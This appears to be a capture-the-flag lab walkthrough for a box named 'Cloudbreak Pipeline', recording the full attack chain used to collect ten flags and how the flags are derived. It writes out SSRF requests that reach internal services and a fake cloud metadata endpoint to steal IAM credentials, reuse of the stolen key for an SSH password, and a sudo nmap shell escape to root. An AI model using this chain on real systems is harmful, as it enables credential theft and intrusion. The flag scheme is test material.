# Cloudbreak Pipeline — Metadata — live-platform walkthrough

Verified 2026-12-17 against a real orchestrator-provisioned instance
(docker backend): all 10 real flags obtained via genuine exploitation,
no shortcuts. No bugs found — nothing needed fixing. (One flaky
`test_cross_team_flag_isolation` run was observed while 5 other forks
shared this same Docker host concurrently — reproduced-and-retried,
confirmed to be host port-allocation contention from that concurrency,
not a bug in this box; passed cleanly in isolation.)

```
curl http://<host>:<web_port>/docs         # Flag 1
curl http://<host>:<web_port>/changelog    # Flag 2 + hint: 169.254.169.254 (fake IMDS)

# SSRF via the app's own fetch-style endpoint reaches an internal-only
# service with no published port:
GET /fetch?url=http://127.0.0.1:5001/ping   # Flag 3

# Pivot the same SSRF to the fake IMDS:
GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/              # Flag 4 + role name "nimbus-deploy-role"
GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/nimbus-deploy-role  # Flag 5 + stolen AccessKeyId

# Use the stolen AccessKeyId against the fake Secrets Manager (wrong/missing key is denied -- confirmed):
GET /fetch?url=http://127.0.0.1:8600/secretsmanager/get-secret-value?SecretId=nimbus/prod/ssh&AccessKeyId=<stolen-key>
# -> Flag 6 + SSH password for svc-deploy

ssh svc-deploy@<host> -p <ssh_port>
cat user.txt     # Flag 7
sudo -l           # -> /usr/bin/nmap
sudo nmap --interactive   # nmap GTFOBins escape -> !sh
cat /var/log/nmap-scan-audit.log               # Flag 8 (root-only)
cat /root/decommission_notes.txt /root/root.txt   # Flags 9-10
```

Every flag value matches `HMAC-SHA256(team_secret, "cloudbreak-intermediate-metadata:<n>")[:10]`
wrapped `HLC{...}`, confirming it validates against the real platform's
`ctf-platform/app/flags.py:expected_flag()`.
